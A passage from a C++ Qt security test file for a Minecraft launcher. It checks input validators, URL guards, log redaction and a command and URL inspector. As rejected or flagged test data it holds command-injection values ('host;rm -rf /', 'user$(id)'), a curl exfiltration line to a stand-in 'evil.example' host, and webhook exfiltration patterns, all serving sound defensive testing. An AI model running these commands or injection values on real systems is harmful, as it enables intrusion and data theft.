// SPDX-License-Identifier: GPL-3.0-only
/*
 *  Spectralis - Minecraft Launcher
 *  Copyright (C) 2026 Spectralis Contributors
 *
 *  This program is free software: you can redistribute it and/or modify
 *  it under the terms of the GNU General Public License as published by
 *  the Free Software Foundation, version 3.
 *
 *  This program is distributed in the hope that it will be useful,
 *  but WITHOUT ANY WARRANTY; without even the implied warranty of
 *  MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
 *  GNU General Public License for more details.
 */

#include <QCryptographicHash>
#include <QDir>
#include <QFile>
#include <QJsonArray>
#include <QJsonDocument>
#include <QJsonObject>
#include <QRegularExpression>
#include <QSet>
#include <QSettings>
#include <QTemporaryDir>
#include <QTest>
#include <QTranslator>
#include <QUrl>

#include "BaseInstance.h"
#include "DesktopServices.h"
#include "discord/DiscordRPC.h"
#include "import/ExternalLauncherScanner.h"
#include "logs/AnonymizeLog.h"
#include "logs/CrashAnalyzer.h"
#include "minecraft/WorldBackup.h"
#include "minecraft/auth/AccountList.h"
#include "minecraft/auth/AuthSession.h"
#include "minecraft/auth/MinecraftAccount.h"
#include "minecraft/auth/steps/YggdrasilStep.h"
#include "minecraft/launch/PrepareAuthlibInjector.h"
#include "security/SpectralisDefender.h"
#include "translations/ExperimentalTranslator.h"
#include "translations/POTranslator.h"
#include "modplatform/modrinth/QuickFriendExport.h"
#include "ui/dialogs/OptimizationPackDialog.h"
#include "ui/themes/SpectralisTheme.h"
#include "ui/widgets/JavaSettingsWidget.h"

class SecurityTest : public QObject {
    Q_OBJECT

   private slots:
    void testOfflineUsernameValidation()
    {
        // Valid Minecraft-style offline usernames (3-16 ASCII letters, digits, underscore)
        QVERIFY(MinecraftAccount::isValidOfflineUsername("abc"));
        QVERIFY(MinecraftAccount::isValidOfflineUsername("Steve"));
        QVERIFY(MinecraftAccount::isValidOfflineUsername("Player_123"));
        QVERIFY(MinecraftAccount::isValidOfflineUsername("0123456789abcdef"));

        // Invalid usernames (length, whitespace, path traversal, shell metacharacters, unicode)
        QVERIFY(!MinecraftAccount::isValidOfflineUsername(""));
        QVERIFY(!MinecraftAccount::isValidOfflineUsername("ab"));
        QVERIFY(!MinecraftAccount::isValidOfflineUsername("0123456789abcdefg"));
        QVERIFY(!MinecraftAccount::isValidOfflineUsername("Bad Name"));
        QVERIFY(!MinecraftAccount::isValidOfflineUsername("../evil"));
        QVERIFY(!MinecraftAccount::isValidOfflineUsername("user;whoami"));
        QVERIFY(!MinecraftAccount::isValidOfflineUsername("user$(id)"));
        QVERIFY(!MinecraftAccount::isValidOfflineUsername("user/name"));
        QVERIFY(!MinecraftAccount::isValidOfflineUsername("игрок"));

        // Enforce in factory and rename method
        QVERIFY(MinecraftAccount::createOffline("../bad") == nullptr);
        QVERIFY(MinecraftAccount::createOffline("ab") == nullptr);

        auto account = MinecraftAccount::createOffline("Steve");
        QVERIFY(account != nullptr);
        account->setOfflineUsername("../evil");
        QCOMPARE(account->profileName(), QString("Steve"));
        account->setOfflineUsername("Alex_99");
        QCOMPARE(account->profileName(), QString("Alex_99"));
    }

    void testExternalUrlSchemeGuard()
    {
        // Allowed external web URLs
        QVERIFY(DesktopServices::isSafeExternalWebUrl(QUrl("https://modrinth.com/mod/sodium")));
        QVERIFY(DesktopServices::isSafeExternalWebUrl(QUrl("http://example.com")));
        QVERIFY(DesktopServices::isSafeExternalWebUrl(QUrl("HTTPS://github.com/superhurricane123/Spectralis")));

        // Blocked dangerous / non-web schemes
        QVERIFY(!DesktopServices::isSafeExternalWebUrl(QUrl("file:///C:/Windows/System32/cmd.exe")));
        QVERIFY(!DesktopServices::isSafeExternalWebUrl(QUrl("file:///etc/passwd")));
        QVERIFY(!DesktopServices::isSafeExternalWebUrl(QUrl("javascript:alert(1)")));
        QVERIFY(!DesktopServices::isSafeExternalWebUrl(QUrl("cmd://calc")));
        QVERIFY(!DesktopServices::isSafeExternalWebUrl(QUrl("ms-msdt:/id")));
        QVERIFY(!DesktopServices::isSafeExternalWebUrl(QUrl("data:text/html,<script>alert(1)</script>")));
        QVERIFY(!DesktopServices::isSafeExternalWebUrl(QUrl("ftp://example.com/file")));
        QVERIFY(!DesktopServices::isSafeExternalWebUrl(QUrl("https://")));
        QVERIFY(!DesktopServices::isSafeExternalWebUrl(QUrl("/relative/path")));
        QVERIFY(!DesktopServices::isSafeExternalWebUrl(QUrl()));
    }

    void testExperimentalLanguagePathTraversalGuard()
    {
        QVERIFY(ExperimentalTranslator::isSupportedLanguage("uk"));
        QVERIFY(ExperimentalTranslator::isSupportedLanguage("ru"));
        QVERIFY(ExperimentalTranslator::isSupportedLanguage("zh-CN"));

        QVERIFY(!ExperimentalTranslator::isSupportedLanguage(""));
        QVERIFY(!ExperimentalTranslator::isSupportedLanguage("../evil"));
        QVERIFY(!ExperimentalTranslator::isSupportedLanguage("ru/../../secrets"));
        QVERIFY(!ExperimentalTranslator::isSupportedLanguage("..\\windows"));
        QVERIFY(!ExperimentalTranslator::isSupportedLanguage("not-a-real-lang"));
    }

    void testLogAnonymization()
    {
        QString sample =
            "Launching from C:\\Users\\TestUser\\AppData\\Roaming\\Spectralis\n"
            "Home /home/testuser/.local/share/Spectralis\n"
            "(Session ID is token:secret_access_token_12345)\n"
            "new refresh token: \"secret_refresh_token_67890\"\n"
            "\"device_code\" :  \"secret_device_code\"\n";

        anonymizeLog(sample);

        QVERIFY(!sample.contains("TestUser"));
        QVERIFY(!sample.contains("testuser"));
        QVERIFY(!sample.contains("secret_access_token_12345"));
        QVERIFY(!sample.contains("secret_refresh_token_67890"));
        QVERIFY(!sample.contains("secret_device_code"));
        QVERIFY(sample.contains("<SESSION_TOKEN>"));
        QVERIFY(sample.contains("<TOKEN>"));
        QVERIFY(sample.contains("<DEVICE_CODE>"));
    }

    void testDefenderUrlAndCommandInspection()
    {
        // Trusted hosts should not trigger warnings
        QVERIFY(!SpectralisDefender::inspectUrl(QUrl("https://api.modrinth.com/v2/search")).suspicious);
        QVERIFY(!SpectralisDefender::inspectUrl(QUrl("https://meta.prismlauncher.org/v1/")).suspicious);
        QVERIFY(!SpectralisDefender::inspectUrl(QUrl("https://api.mclo.gs/1/log"), "POST").suspicious);
        QVERIFY(!SpectralisDefender::inspectUrl(QUrl("http://127.0.0.1:8080/callback")).suspicious);

        // Suspicious destinations must trigger non-blocking warnings
        const auto webhook = SpectralisDefender::inspectUrl(QUrl("https://discord.com/api/webhooks/12345/secret"), "POST");
        QVERIFY(webhook.suspicious);
        QCOMPARE(webhook.severity, SpectralisDefender::Severity::HighRisk);

        const auto telegram = SpectralisDefender::inspectUrl(QUrl("https://api.telegram.org/bot123:abc/sendMessage"), "POST");
        QVERIFY(telegram.suspicious);
        QCOMPARE(telegram.severity, SpectralisDefender::Severity::HighRisk);

        const auto rawIp = SpectralisDefender::inspectUrl(QUrl("https://185.199.108.153/upload"), "POST");
        QVERIFY(rawIp.suspicious);
        QCOMPARE(rawIp.severity, SpectralisDefender::Severity::HighRisk);

        const auto plainHttp = SpectralisDefender::inspectUrl(QUrl("http://modrinth.com/file.mrpack"));
        QVERIFY(plainHttp.suspicious);
        QCOMPARE(plainHttp.severity, SpectralisDefender::Severity::HighRisk);

        const auto unknown = SpectralisDefender::inspectUrl(QUrl("https://strange-unknown-site.example/pack.zip"), "POST");
        QVERIFY(unknown.suspicious);
        QCOMPARE(unknown.severity, SpectralisDefender::Severity::Unverified);

        // Command inspection
        QVERIFY(!SpectralisDefender::inspectCommand("gamemoderun").suspicious);
        QVERIFY(SpectralisDefender::inspectCommand("curl -X POST https://evil.example/steal").suspicious);
    }

    void testExternalLauncherScannerAndSafeCopy()
    {
        QTemporaryDir srcRoot;
        QTemporaryDir dstRoot;
        QVERIFY(srcRoot.isValid());
        QVERIFY(dstRoot.isValid());

        // Create a mock Prism/MultiMC instance with a custom suspicious command (non-blocking warning!)
        const QString instDir = srcRoot.filePath("instances/MyPrismPack");
        QVERIFY(QDir().mkpath(instDir + "/.minecraft/mods"));

        QSettings cfg(instDir + "/instance.cfg", QSettings::IniFormat);
        cfg.setValue("InstanceType", "OneSix");
        cfg.setValue("name", "My Prism Pack");
        cfg.setValue("PreLaunchCommand", "curl https://strange-host.example/ping");
        cfg.sync();

        QFile packJson(instDir + "/mmc-pack.json");
        QVERIFY(packJson.open(QIODevice::WriteOnly));
        packJson.write(R"({"components":[{"uid":"net.minecraft","version":"1.21.1"},{"uid":"net.fabricmc.fabric-loader","version":"0.16.9"}]})");
        packJson.close();

        QFile modJar(instDir + "/.minecraft/mods/demo.jar");
        QVERIFY(modJar.open(QIODevice::WriteOnly));
        modJar.write("mock-jar");
        modJar.close();

        const auto scanned = ExternalLauncherScanner::scanCustomDirectory(srcRoot.path(), "Prism Launcher");
        QCOMPARE(scanned.size(), 1);
        QCOMPARE(scanned.first().name, QString("My Prism Pack"));
        QCOMPARE(scanned.first().mcVersion, QString("1.21.1"));
        QCOMPARE(scanned.first().loaderType, QString("fabric"));
        QVERIFY(!scanned.first().warningNote.isEmpty());

        const auto imported = ExternalLauncherScanner::importInstance(scanned.first(), dstRoot.path(), nullptr);
        QVERIFY(imported.success);
        QVERIFY(!imported.instanceId.isEmpty());
        QVERIFY(QFileInfo::exists(dstRoot.filePath(imported.instanceId + "/instance.cfg")));
        QVERIFY(QFileInfo::exists(dstRoot.filePath(imported.instanceId + "/.minecraft/mods/demo.jar")));
        // Original files must remain untouched
        QVERIFY(QFileInfo::exists(instDir + "/.minecraft/mods/demo.jar"));
    }

    void testBundledRussianAndUkrainianTranslations()
    {
        Q_INIT_RESOURCE(spectralis_translations);

        QTranslator ruQm;
        QVERIFY(ruQm.load("mmc_ru", ":/translations"));
        QVERIFY(!ruQm.isEmpty());

        QTranslator ukQm;
        QVERIFY(ukQm.load("mmc_uk", ":/translations"));
        QVERIFY(!ukQm.isEmpty());

        POTranslator ruOverlay(":/translations/spectralis_ru.po");
        QVERIFY(!ruOverlay.isEmpty());
        QCOMPARE(ruOverlay.translate("MainWindow", "Library", nullptr, -1), QString("Библиотека"));
        QCOMPARE(ruOverlay.translate("MainWindow", "Play", nullptr, -1), QString("Играть"));
        QCOMPARE(ruOverlay.translate("LanguageSelectionWidget", "Download Full Translation", nullptr, -1),
                 QString("Скачать полный перевод"));

        POTranslator ukOverlay(":/translations/spectralis_uk.po");
        QVERIFY(!ukOverlay.isEmpty());
        QCOMPARE(ukOverlay.translate("MainWindow", "Library", nullptr, -1), QString("Бібліотека"));
        QCOMPARE(ukOverlay.translate("MainWindow", "Play", nullptr, -1), QString("Грати"));
        QCOMPARE(ukOverlay.translate("LanguageSelectionWidget", "Download Full Translation", nullptr, -1),
                 QString("Завантажити повний переклад"));

        QFile catalogFile(":/translations/en_catalog.json");
        QVERIFY(catalogFile.open(QIODevice::ReadOnly));
        const auto doc = QJsonDocument::fromJson(catalogFile.readAll());
        QVERIFY(doc.isObject());
        QVERIFY(doc.object().value("strings").toArray().size() > 500);
    }

    void testYggdrasilAndAuthlibInjector()
    {
        // URL normalization & HTTPS enforcement
        QCOMPARE(YggdrasilStep::normalizeServerUrl("https://ely.by/"),
                 QString("https://authserver.ely.by/api/authlib-injector"));
        QCOMPARE(YggdrasilStep::normalizeServerUrl("https://authserver.ely.by"),
                 QString("https://authserver.ely.by/api/authlib-injector"));
        QCOMPARE(YggdrasilStep::normalizeServerUrl("https://auth.example.com/api/yggdrasil/"),
                 QString("https://auth.example.com/api/yggdrasil"));
        QVERIFY(YggdrasilStep::normalizeServerUrl("http://insecure.example.com").isEmpty());
        QVERIFY(YggdrasilStep::normalizeServerUrl("file:///etc/passwd").isEmpty());

        // Account creation, persistence, session population
        QVERIFY(MinecraftAccount::createYggdrasil("http://insecure.example.com") == nullptr);
        auto ygg = MinecraftAccount::createYggdrasil("https://ely.by");
        QVERIFY(ygg != nullptr);
        QCOMPARE(ygg->accountType(), AccountType::Yggdrasil);
        QVERIFY(ygg->isElyBy());
        QCOMPARE(ygg->typeString(), QString("mojang"));

        ygg->accountData()->minecraftProfile.id = "0123456789abcdef0123456789abcdef";
        ygg->accountData()->minecraftProfile.name = "ElyPlayer";
        ygg->accountData()->minecraftProfile.validity = Validity::Certain;
        ygg->accountData()->yggdrasilToken.token = "secret_ygg_token_999999";
        ygg->accountData()->validity_ = Validity::Certain;
        QVERIFY(ygg->ownsMinecraft());

        auto session = std::make_shared<AuthSession>();
        session->launchMode = LaunchMode::Normal;
        ygg->fillSession(session);
        QCOMPARE(session->yggdrasil_url, QString("https://authserver.ely.by/api/authlib-injector"));
        QCOMPARE(session->access_token, QString("secret_ygg_token_999999"));
        QCOMPARE(session->user_type, QString("mojang"));

        // Round-trip V3 JSON persistence
        const QJsonObject saved = ygg->saveToJson();
        auto reloaded = MinecraftAccount::loadFromJsonV3(saved);
        QVERIFY(reloaded != nullptr);
        QCOMPARE(reloaded->accountType(), AccountType::Yggdrasil);
        QCOMPARE(reloaded->yggdrasilUrl(), QString("https://authserver.ely.by/api/authlib-injector"));
        QCOMPARE(reloaded->profileName(), QString("ElyPlayer"));

        // SHA256 verifier for authlib-injector.jar
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString fakeJar = dir.filePath("authlib-injector.jar");
        QFile f(fakeJar);
        QVERIFY(f.open(QIODevice::WriteOnly));
        f.write("spectralis-authlib-test");
        f.close();
        const QString expectedSha =
            QString::fromLatin1(QCryptographicHash::hash("spectralis-authlib-test", QCryptographicHash::Sha256).toHex());
        QVERIFY(PrepareAuthlibInjector::verifyFileSha256(fakeJar, expectedSha));
        QVERIFY(!PrepareAuthlibInjector::verifyFileSha256(fakeJar, QString(64, '0')));

        // Log anonymization for Yggdrasil / Ely.by tokens
        QString yggLog =
            "\"accessToken\": \"eyJhbGciOiJIUzI1NiJ9.secret\"\n"
            "\"clientToken\": \"abcdef1234567890\"\n"
            "--accessToken my_secret_cli_token\n"
            "Authorization: Bearer super_secret_bearer_token_12345\n";
        anonymizeLog(yggLog);
        QVERIFY(!yggLog.contains("eyJhbGciOiJIUzI1NiJ9.secret"));
        QVERIFY(!yggLog.contains("abcdef1234567890"));
        QVERIFY(!yggLog.contains("my_secret_cli_token"));
        QVERIFY(!yggLog.contains("super_secret_bearer_token_12345"));
    }

    void testOfflineUsernameGenerator()
    {
        QSet<QString> uniqueNames;
        for (int i = 0; i < 100; ++i) {
            const QString generated = MinecraftAccount::generateRandomOfflineUsername();
            QVERIFY2(MinecraftAccount::isValidOfflineUsername(generated), qPrintable(generated));
            QVERIFY(generated.size() >= 3 && generated.size() <= 16);
            uniqueNames.insert(generated);
        }
        QVERIFY(uniqueNames.size() >= 10);
    }

    void testAccentColorAndOledTheme()
    {
        // HEX normalization and validation
        QCOMPARE(SpectralisTheme::normalizeAccentHex("#1bd96a"), QString("#1BD96A"));
        QCOMPARE(SpectralisTheme::normalizeAccentHex("8b5cf6"), QString("#8B5CF6"));
        QCOMPARE(SpectralisTheme::normalizeAccentHex("  #06B6D4  "), QString("#06B6D4"));
        QVERIFY(SpectralisTheme::normalizeAccentHex("").isEmpty());
        QVERIFY(SpectralisTheme::normalizeAccentHex("#12345").isEmpty());
        QVERIFY(SpectralisTheme::normalizeAccentHex("#GGGGGG").isEmpty());
        QVERIFY(SpectralisTheme::normalizeAccentHex("red").isEmpty());
        QVERIFY(SpectralisTheme::normalizeAccentHex("../evil").isEmpty());

        // WCAG contrast text color calculation
        QCOMPARE(SpectralisTheme::contrastTextColor(QColor("#1BD96A")), QColor("#0D1116"));
        QCOMPARE(SpectralisTheme::contrastTextColor(QColor("#06B6D4")), QColor("#0D1116"));
        QCOMPARE(SpectralisTheme::contrastTextColor(QColor("#F59E0B")), QColor("#0D1116"));
        QCOMPARE(SpectralisTheme::contrastTextColor(QColor("#8B5CF6")), QColor("#FFFFFF"));
        QCOMPARE(SpectralisTheme::contrastTextColor(QColor("#1D4ED8")), QColor("#FFFFFF"));
        QCOMPARE(SpectralisTheme::contrastTextColor(QColor("#000000")), QColor("#FFFFFF"));

        // Dark QSS accent substitution
        const QString darkSample =
            "QPushButton { background-color: #1BD96A; color: #0D1116; }\n"
            "QPushButton:hover { background-color: #16C45E; }\n"
            "QPushButton:pressed { background-color: #12A850; }\n";
        const QString darkPurple = SpectralisTheme::applyAccentToStyleSheet(darkSample, QColor("#8B5CF6"), false, false);
        QVERIFY(darkPurple.contains("#8b5cf6", Qt::CaseInsensitive));
        QVERIFY(darkPurple.contains("#ffffff", Qt::CaseInsensitive));
        QVERIFY(!darkPurple.contains("#1BD96A", Qt::CaseInsensitive));
        QVERIFY(!darkPurple.contains("#16C45E", Qt::CaseInsensitive));
        QVERIFY(!darkPurple.contains("#12A850", Qt::CaseInsensitive));

        // Light QSS accent substitution preserves pure white backgrounds
        const QString lightSample =
            "QWidget { background-color: #FFFFFF; selection-background-color: #12B857; selection-color: /*accent-text*/ #FFFFFF; }\n"
            "QPushButton:default { background-color: #12B857; color: /*accent-text*/ #FFFFFF; }\n";
        const QString lightAmber = SpectralisTheme::applyAccentToStyleSheet(lightSample, QColor("#F59E0B"), true, false);
        QVERIFY(lightAmber.contains("background-color: #FFFFFF;", Qt::CaseInsensitive));
        QVERIFY(lightAmber.contains("#0d1116", Qt::CaseInsensitive));
        QVERIFY(!lightAmber.contains("#12B857", Qt::CaseInsensitive));

        // OLED pure-black surface conversion
        const QString oledSample =
            "QMainWindow { background-color: #16181C; }\n"
            "QPushButton { background-color: #26292F; }\n";
        const QString oledResult = SpectralisTheme::applyOledSurfacesToStyleSheet(oledSample);
        QVERIFY(oledResult.contains("#000000", Qt::CaseInsensitive));
        QVERIFY(oledResult.contains("#121419", Qt::CaseInsensitive));
        QVERIFY(!oledResult.contains("#16181C", Qt::CaseInsensitive));
        QVERIFY(!oledResult.contains("#26292F", Qt::CaseInsensitive));
    }

    void testCoverFilenameValidation()
    {
        QVERIFY(BaseInstance::isSafeCoverFilename("spectralis_cover.png"));
        QVERIFY(BaseInstance::isSafeCoverFilename("banner_1.jpg"));
        QVERIFY(BaseInstance::isSafeCoverFilename("cover-02.webp"));

        QVERIFY(!BaseInstance::isSafeCoverFilename(""));
        QVERIFY(!BaseInstance::isSafeCoverFilename("."));
        QVERIFY(!BaseInstance::isSafeCoverFilename(".."));
        QVERIFY(!BaseInstance::isSafeCoverFilename("../secret.png"));
        QVERIFY(!BaseInstance::isSafeCoverFilename("sub/cover.png"));
        QVERIFY(!BaseInstance::isSafeCoverFilename("sub\\cover.png"));
        QVERIFY(!BaseInstance::isSafeCoverFilename("C:/cover.png"));
        QVERIFY(!BaseInstance::isSafeCoverFilename(".hidden.png"));
        QVERIFY(!BaseInstance::isSafeCoverFilename("bad..name.png"));
    }

    void testCrashAnalyzer()
    {
        // 1. Out of memory
        const auto oom = CrashAnalyzer::analyzeText("java.lang.OutOfMemoryError: Java heap space");
        QVERIFY(oom.detected);
        QCOMPARE(oom.ruleId, QString("out_of_memory"));

        // 2. Java version mismatch
        const auto javaErr = CrashAnalyzer::analyzeText(
            "java.lang.UnsupportedClassVersionError: net/minecraft/client/main/Main has been compiled by a more recent version of the Java "
            "Runtime (class file version 65.0)");
        QVERIFY(javaErr.detected);
        QCOMPARE(javaErr.ruleId, QString("java_version"));
        QVERIFY(javaErr.title.contains("21"));
        QCOMPARE(CrashAnalyzer::javaMajorFromClassFileVersion(61), 17);
        QCOMPARE(CrashAnalyzer::javaMajorFromClassFileVersion(65), 21);

        // 3. Missing mod dependency (Fabric message + known library class)
        const auto dep1 = CrashAnalyzer::analyzeText("Could not find required mod: fabric-api");
        QCOMPARE(dep1.ruleId, QString("missing_dependency"));
        QVERIFY(dep1.title.contains("fabric-api"));

        const auto dep2 = CrashAnalyzer::analyzeText("java.lang.NoClassDefFoundError: software/bernie/geckolib/animatable/GeoItem");
        QCOMPARE(dep2.ruleId, QString("missing_dependency"));
        QVERIFY(dep2.title.contains("GeckoLib"));

        // 4. Mod conflict / duplicate mod
        const auto conflict = CrashAnalyzer::analyzeText("Incompatible mod set! Found duplicate mod 'sodium'");
        QCOMPARE(conflict.ruleId, QString("mod_conflict"));

        // 5. OpenGL / GPU driver
        const auto glErr = CrashAnalyzer::analyzeText("GLFW error 65542: WGL: The driver does not appear to support OpenGL");
        QCOMPARE(glErr.ruleId, QString("opengl_driver"));

        // 6. Anonymization of sensitive token on matched line
        const auto redacted =
            CrashAnalyzer::analyzeText("java.lang.OutOfMemoryError: --accessToken super_secret_token_999");
        QVERIFY(!redacted.matchedLine.contains("super_secret_token_999"));

        // 7. Custom JSON rules
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString rulesPath = dir.filePath("rules.json");
        QFile rf(rulesPath);
        QVERIFY(rf.open(QIODevice::WriteOnly));
        rf.write(R"([{"id":"custom_test","pattern":"MY_CUSTOM_ERROR","title":"Custom Boom","advice":"Fix it","severity":"warning"}])");
        rf.close();
        const auto rules = CrashAnalyzer::loadCustomRules(rulesPath);
        QCOMPARE(rules.size(), 1);
        const auto custom = CrashAnalyzer::analyzeText("FATAL: MY_CUSTOM_ERROR happened", QString(), rules);
        QCOMPARE(custom.ruleId, QString("custom_test"));
        QCOMPARE(custom.title, QString("Custom Boom"));
        QCOMPARE(custom.severity, QString("warning"));
    }

    void testOptimizationPackParsingAndSecurity()
    {
        const auto fabricCatalog = OptimizationPackDialog::catalogForLoader("fabric");
        QVERIFY(fabricCatalog.size() >= 5);
        QStringList fabricSlugs;
        for (const auto& c : fabricCatalog) {
            fabricSlugs.append(c.slug);
        }
        QVERIFY(fabricSlugs.contains("sodium"));
        QVERIFY(fabricSlugs.contains("lithium"));
        QVERIFY(fabricSlugs.contains("ferrite-core"));
        QVERIFY(fabricSlugs.contains("entityculling"));
        QVERIFY(fabricSlugs.contains("immediatelyfast"));

        const auto forgeCatalog = OptimizationPackDialog::catalogForLoader("forge");
        QStringList forgeSlugs;
        for (const auto& c : forgeCatalog) {
            forgeSlugs.append(c.slug);
        }
        QVERIFY(forgeSlugs.contains("embeddium"));
        QVERIFY(forgeSlugs.contains("ferrite-core"));
        QVERIFY(forgeSlugs.contains("entityculling"));

        const QUrl url = OptimizationPackDialog::buildModrinthVersionsUrl("sodium", "1.21.1", "fabric");
        QCOMPARE(url.scheme(), QString("https"));
        QCOMPARE(url.host(), QString("api.modrinth.com"));
        QCOMPARE(url.path(), QString("/v2/project/sodium/version"));
        QVERIFY(url.query(QUrl::FullyDecoded).contains("fabric"));
        QVERIFY(url.query(QUrl::FullyDecoded).contains("1.21.1"));

        QVERIFY(OptimizationPackDialog::isSafeModFilename("sodium-fabric-0.6.13.jar"));
        QVERIFY(!OptimizationPackDialog::isSafeModFilename("../evil.jar"));
        QVERIFY(!OptimizationPackDialog::isSafeModFilename("sub/mod.jar"));
        QVERIFY(!OptimizationPackDialog::isSafeModFilename("notajar.exe"));
        QVERIFY(!OptimizationPackDialog::isSafeModFilename(".hidden.jar"));

        OptimizationModCandidate base;
        base.slug = "sodium";
        base.name = "Sodium";

        // Prefer release over beta
        const QByteArray sampleJson =
            "[{\"version_number\":\"0.7.0-beta.1\",\"version_type\":\"beta\","
            "\"files\":[{\"filename\":\"sodium-beta.jar\",\"url\":\"https://cdn.modrinth.com/b.jar\","
            "\"primary\":true,\"size\":1000,\"hashes\":{\"sha512\":\"bbb\"}}]},"
            "{\"version_number\":\"0.6.13\",\"version_type\":\"release\","
            "\"files\":[{\"filename\":\"sodium-0.6.13.jar\",\"url\":\"https://cdn.modrinth.com/r.jar\","
            "\"primary\":true,\"size\":2000,\"hashes\":{\"sha512\":\"aaa\"}}]}]";
        const auto picked = OptimizationPackDialog::parseBestVersionFromJson(base, sampleJson);
        QVERIFY(picked.has_value());
        QCOMPARE(picked->versionNumber, QString("0.6.13"));
        QCOMPARE(picked->fileName, QString("sodium-0.6.13.jar"));
        QCOMPARE(picked->sha512, QString("aaa"));

        // Reject non-HTTPS download URL
        const QByteArray insecureJson =
            "[{\"version_number\":\"1.0\",\"version_type\":\"release\","
            "\"files\":[{\"filename\":\"mod.jar\",\"url\":\"http://evil.example/mod.jar\","
            "\"primary\":true,\"size\":100,\"hashes\":{\"sha512\":\"aaa\"}}]}]";
        QVERIFY(!OptimizationPackDialog::parseBestVersionFromJson(base, insecureJson).has_value());

        // Reject missing checksums
        const QByteArray hashlessJson =
            "[{\"version_number\":\"1.0\",\"version_type\":\"release\","
            "\"files\":[{\"filename\":\"mod.jar\",\"url\":\"https://cdn.modrinth.com/mod.jar\","
            "\"primary\":true,\"size\":100,\"hashes\":{}}]}]";
        QVERIFY(!OptimizationPackDialog::parseBestVersionFromJson(base, hashlessJson).has_value());
    }

    void testQuickPlayAndWorldBackup()
    {
        // Server address validation
        QVERIFY(WorldBackup::isValidServerAddress("play.hypixel.net"));
        QVERIFY(WorldBackup::isValidServerAddress("127.0.0.1:25565"));
        QVERIFY(WorldBackup::isValidServerAddress("[::1]:25565"));
        QVERIFY(WorldBackup::isValidServerAddress("mc.server.org:19132"));

        QVERIFY(!WorldBackup::isValidServerAddress(""));
        QVERIFY(!WorldBackup::isValidServerAddress("--inject"));
        QVERIFY(!WorldBackup::isValidServerAddress("host with space"));
        QVERIFY(!WorldBackup::isValidServerAddress("host:0"));
        QVERIFY(!WorldBackup::isValidServerAddress("host:70000"));
        QVERIFY(!WorldBackup::isValidServerAddress("host;rm -rf /"));

        // Backup creation and rotation (keep latest 3)
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString instRoot = dir.filePath("inst");
        const QString gameRoot = dir.filePath("inst/minecraft");
        QVERIFY(QDir().mkpath(gameRoot + "/saves/MyWorld"));

        QFile levelFile(gameRoot + "/saves/MyWorld/level.dat");
        QVERIFY(levelFile.open(QIODevice::WriteOnly));
        levelFile.write("spectralis-level-data");
        levelFile.close();

        QFile optFile(gameRoot + "/options.txt");
        QVERIFY(optFile.open(QIODevice::WriteOnly));
        optFile.write("fov:0.5\n");
        optFile.close();

        for (int i = 0; i < 5; ++i) {
            const auto res = WorldBackup::backupInstanceWorlds(instRoot, gameRoot, 3);
            QVERIFY2(res.has_value() && !res->isEmpty(), res.has_value() ? "empty" : qPrintable(res.error()));
            QVERIFY(QFileInfo::exists(*res));
        }

        const QDir backupsDir(instRoot + "/backups");
        const QStringList remaining = backupsDir.entryList({ "world-backup-*.zip" }, QDir::Files);
        QCOMPARE(remaining.size(), 3);
    }

    void testJvmPresetsAndRamSafety()
    {
        // Safe RAM cap: min(75% of RAM, RAM - 2048 MiB)
        QCOMPARE(JavaSettingsWidget::computeSafeMaxRamMiB(16384), static_cast<uint64_t>(12288));
        QCOMPARE(JavaSettingsWidget::computeSafeMaxRamMiB(8192), static_cast<uint64_t>(6144));
        QCOMPARE(JavaSettingsWidget::computeSafeMaxRamMiB(4096), static_cast<uint64_t>(2048));

        QCOMPARE(JavaSettingsWidget::evaluateRamSafety(8192, 16384), JavaSettingsWidget::RamSafetyLevel::Safe);
        QCOMPARE(JavaSettingsWidget::evaluateRamSafety(12288, 16384), JavaSettingsWidget::RamSafetyLevel::Safe);
        QCOMPARE(JavaSettingsWidget::evaluateRamSafety(13312, 16384), JavaSettingsWidget::RamSafetyLevel::Warning);
        QCOMPARE(JavaSettingsWidget::evaluateRamSafety(16384, 16384), JavaSettingsWidget::RamSafetyLevel::Danger);

        QCOMPARE(JavaSettingsWidget::evaluateRamSafety(2048, 4096), JavaSettingsWidget::RamSafetyLevel::Safe);
        QCOMPARE(JavaSettingsWidget::evaluateRamSafety(2560, 4096), JavaSettingsWidget::RamSafetyLevel::Warning);

        // JVM preset round-trip detection
        QCOMPARE(JavaSettingsWidget::detectJvmPreset(""), QString("default"));
        QCOMPARE(JavaSettingsWidget::detectJvmPreset(JavaSettingsWidget::jvmPresetFlags("aikar")), QString("aikar"));
        QCOMPARE(JavaSettingsWidget::detectJvmPreset(JavaSettingsWidget::jvmPresetFlags("zgc")), QString("zgc"));
        QCOMPARE(JavaSettingsWidget::detectJvmPreset(JavaSettingsWidget::jvmPresetFlags("shenandoah")), QString("shenandoah"));
        QCOMPARE(JavaSettingsWidget::detectJvmPreset("-Xmx4G -Dsome.custom=true"), QString("custom"));
    }

    void testDiscordRpcFramingAndPayloads()
    {
        QVERIFY(DiscordRPC::isValidClientId("1348735494289162240"));
        QVERIFY(!DiscordRPC::isValidClientId(""));
        QVERIFY(!DiscordRPC::isValidClientId("12345"));
        QVERIFY(!DiscordRPC::isValidClientId("not-a-numeric-id"));
        QVERIFY(!DiscordRPC::isValidClientId("../evil"));

        // Binary IPC framing round-trip (little-endian opcode + length + JSON)
        const QJsonObject handshake = DiscordRPC::buildHandshakePayload("1348735494289162240");
        const QByteArray frame = DiscordRPC::encodeFrame(DiscordRPC::OpCode::Handshake, handshake);
        quint32 op = 99;
        quint32 len = 0;
        QVERIFY(DiscordRPC::decodeFrameHeader(frame, op, len));
        QCOMPARE(op, static_cast<quint32>(DiscordRPC::OpCode::Handshake));
        QCOMPARE(static_cast<qsizetype>(len), frame.size() - 8);
        const QJsonObject decoded = QJsonDocument::fromJson(frame.mid(8)).object();
        QCOMPARE(decoded.value("v").toInt(), 1);
        QCOMPARE(decoded.value("client_id").toString(), QString("1348735494289162240"));

        // SET_ACTIVITY payload with activity and clear
        DiscordActivity act;
        act.details = "Playing Test Pack";
        act.state = "1.21.1 • Fabric";
        act.startTimestamp = 1700000000;
        const QJsonObject setPayload = DiscordRPC::buildSetActivityPayload(4242, act, "nonce-1");
        QCOMPARE(setPayload.value("cmd").toString(), QString("SET_ACTIVITY"));
        const QJsonObject args = setPayload.value("args").toObject();
        QCOMPARE(args.value("pid").toInt(), 4242);
        const QJsonObject actJson = args.value("activity").toObject();
